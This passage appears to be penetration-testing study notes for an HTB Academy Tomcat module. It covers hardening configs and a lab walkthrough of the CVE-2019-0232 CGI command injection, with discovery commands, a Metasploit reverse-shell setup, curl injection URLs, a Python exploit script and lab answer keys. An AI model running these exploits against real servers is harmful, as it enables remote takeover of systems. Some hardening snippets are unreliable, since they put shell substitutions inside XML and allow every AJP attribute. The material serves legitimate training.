> [!INFO] Tomcat Security Hardening Guide (XML Configs)
> **Authentication and Authorization (`tomcat-users.xml` & `context.xml`):**
> ```xml
> <!-- Secure tomcat-users.xml configuration -->
> <tomcat-users>
>   <!-- Remove default users and weak credentials -->
>   <!-- <user username="tomcat" password="tomcat" roles="manager-gui" /> -->
>   
>   <!-- Use strong, complex passwords -->
>   <role rolename="manager-gui" />
>   <user username="admin_$(openssl rand -hex 8)" 
>         password="$(openssl rand -base64 32)" 
>         roles="manager-gui" />
> </tomcat-users>
> 
> <!-- Implement IP restrictions in context.xml -->
> <Context antiResourceLocking="false" privileged="true">
>   <Valve className="org.apache.catalina.valves.RemoteAddrValve"
>          allow="192\.168\.1\.\d+|127\.0\.0\.1" />
> </Context>
> ```
> 
> **Network Security Configuration (`server.xml`):**
> ```xml
> <!-- Disable AJP connector if not required -->
> <!-- <Connector port="8009" protocol="AJP/1.3" redirectPort="8443" /> -->
> 
> <!-- Secure AJP configuration if required -->
> <Connector port="8009" protocol="AJP/1.3" 
>            secretRequired="true" 
>            secret="$(openssl rand -base64 32)"
>            allowedRequestAttributesPattern=".*" />
> ```

> [!EXAMPLE] Advanced Security Controls (Bash)
> ```bash
> # Remove default applications
> rm -rf /opt/tomcat/webapps/docs
> rm -rf /opt/tomcat/webapps/examples
> rm -rf /opt/tomcat/webapps/host-manager
> rm -rf /opt/tomcat/webapps/manager  # If not required
> 
> # File system permissions
> chown -R tomcat:tomcat /opt/tomcat
> chmod -R 750 /opt/tomcat
> chmod 640 /opt/tomcat/conf/*
> 
> # Remove server version disclosure
> # Add to server.xml: server="Apache"
> ```

---

## 💥 Tomcat CGI Exploitation (CVE-2019-0232)

> [!BUG] Vulnerability Overview
> **CVE-2019-0232** represents a **critical remote code execution vulnerability** affecting Tomcat installations on **Windows systems**. This vulnerability exploits **CGI servlet misconfigurations** combined with **Java Runtime Environment command-line argument parsing bugs** to achieve **arbitrary command execution** with **SYSTEM privileges**.
> 
> **Technical Details:**
> - **Vulnerability Type:** Remote Code Execution (RCE)
> - **Affected Versions:** 9.0.0.M1 to 9.0.17, 8.5.0 to 8.5.39, 7.0.0 to 7.0.93
> - **Platform:** **Windows only**
> - **Requirement:** `enableCmdLineArguments` enabled on CGI servlet
> - **CVSS Score:** 9.8 (Critical)
> - **Root Cause:** JRE command-line argument parsing flaw on Windows

### Skills Assessment Walkthrough

> [!SUCCESS] Question 1: "What vulnerable application is running?"
> **Discovery Methodology:**
> ```bash
> nmap -A -Pn TARGET_IP
> # PORT     STATE SERVICE       VERSION
> # 8080/tcp open  http          Apache Tomcat/Coyote JSP engine 1.1
> # Service Info: OS: Windows
> ```
> **Answer:** `Apache Tomcat/9.0.0.M1`

> [!SUCCESS] Question 2: "What port is this application running on?"
> **Answer:** `8080`

> [!SUCCESS] Question 3: "What version of the application is in use?"
> **Answer:** `9.0.0.M1`

> [!SUCCESS] Question 4: "Exploit the application to obtain a shell and submit the contents of the flag.txt file on the Administrator desktop."
> **Step 1: CGI Script Discovery**
> ```bash
> # Fuzz for CGI batch files (Windows-specific)
> gobuster dir -u http://TARGET_IP:8080/cgi/ \
>   -w /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt \
>   -x .bat -t 50 -k -q
> # Expected findings: /cmd.bat, /Cmd.bat
> ```
> 
> **Step 2: Metasploit Exploitation Setup**
> ```bash
> msfconsole -q
> use exploit/windows/http/tomcat_cgi_cmdlineargs
> set RHOSTS TARGET_IP
> set TARGETURI /cgi/cmd.bat
> set LHOST tun0
> set FORCEEXPLOIT true
> exploit
> ```
> 
> **Step 5: Flag Retrieval**
> ```bash
> # Inside Meterpreter:
> cat C:/Users/Administrator/Desktop/flag.txt
> ```
> **Answer:** `f55763d31a8f63ec935abd07aee5d3d0`

### Alternative Exploitation Methods (Manual & Python)

> [!EXAMPLE] Manual Command Injection (Educational)
> ```bash
> # Direct URL-based command injection
> # Basic test
> curl "http://TARGET_IP:8080/cgi/cmd.bat?&dir"
> 
> # Whoami execution (Requires full path and URL encoding)
> curl "http://TARGET_IP:8080/cgi/cmd.bat?&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe"
> 
> # PowerShell reverse shell (URL-encoded)
> curl "http://TARGET_IP:8080/cgi/cmd.bat?&powershell+-e+<BASE64_PAYLOAD>"
> ```

> [!EXAMPLE] Python Exploit Script
> ```python
> #!/usr/bin/env python3
> 
> import requests
> import urllib.parse
> import argparse
> 
> def exploit_cve_2019_0232(target_url, command):
>     """
>     CVE-2019-0232 Tomcat CGI Command Injection Exploit
>     """
>     # URL encode the command
>     encoded_cmd = urllib.parse.quote(command, safe='')
>     
>     # Construct exploit URL
>     exploit_url = f"{target_url}?&{encoded_cmd}"
>     
>     try:
>         response = requests.get(exploit_url, timeout=10)
>         
>         if response.status_code == 200:
>             print(f"[+] Command executed successfully:")
>             print(response.text)
>         else:
>             print(f"[-] Exploit failed with status: {response.status_code}")
>             
>     except requests.exceptions.RequestException as e:
>         print(f"[-] Request failed: {e}")
> 
> # Usage example:
> # python3 cve_2019_0232.py -u http://target:8080/cgi/cmd.bat -c "c:\windows\system32\whoami.exe"
> ```

> [!INFO] Technical Analysis & Exploitation Requirements
> **Vulnerability Root Cause:**
> 1. Windows JRE argument parsing flaw
> 2. CGI servlet `enableCmdLineArguments=true`
> 3. Query parameters passed as command arguments
> 4. Special character filter bypass via URL encoding
> 5. Command separator (`&`) enables injection
> 
> **Prerequisites for successful exploitation:**
> - ✓ Windows operating system
> - ✓ Tomcat version 9.0.0.M1 to 9.0.17 (or equivalent 8.5.x/7.0.x)
> - ✓ CGI servlet enabled with `enableCmdLineArguments=true`
> - ✓ Accessible `.bat` files in `/cgi/` directory

### HTB Academy Lab: CGI Command Injection

> [!SUCCESS] Lab Question: "After running the URL Encoded 'whoami' payload, what user is tomcat running as?"
> **Step 1: Service Discovery**
> ```bash
> nmap -p- -sC -Pn TARGET --open
> # Result: Apache Tomcat/9.0.17 on port 8080
> ```
> 
> **Step 2: CGI Script Discovery**
> ```bash
> ffuf -w /usr/share/dirb/wordlists/common.txt -u http://TARGET:8080/cgi/FUZZ.bat
> # Found: welcome.bat
> ```
> 
> **Step 3: Command Injection Exploitation**
> ```bash
> # Whoami command (URL-encoded to bypass filters)
> http://TARGET:8080/cgi/welcome.bat?&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe
> ```
> **Key Technical Details:**
> - **Command separator:** `&` allows command chaining
> - **URL encoding required:** Bypasses Tomcat's special character filter
> - **Full path needed:** PATH variable unset in CGI environment
> 
> **Expected Answer:** `nt authority\system` (or specific service account)

---

## 🔗 Next Steps

> [!TODO] After mastering Tomcat exploitation:
> 1. **[Jenkins Discovery & Attacks](jenkins-discovery-attacks.md)** - CI/CD pipeline exploitation
> 2. **[Java Deserialization Attacks](java-deserialization.md)** - Advanced Java vulnerability analysis
> 3. **[Spring Boot Security Assessment](spring-boot-security.md)** - Framework-specific exploitation

> [!TLDR] Key Takeaway
> Tomcat exploitation represents **one of the highest-impact attack vectors** in enterprise environments, providing **immediate remote code execution** with **frequent SYSTEM/root privileges**. Master **manager interface abuse**, **WAR file deployment**, and **JSP web shell techniques** for **reliable penetration testing success** across **internal and external assessments**.
> 
> **⚔️ Professional Impact:** Tomcat compromises often lead to **complete domain takeover** in **Active Directory environments** and **critical data exposure** in **Linux server infrastructures**, making these skills **essential for advanced penetration testing**.
```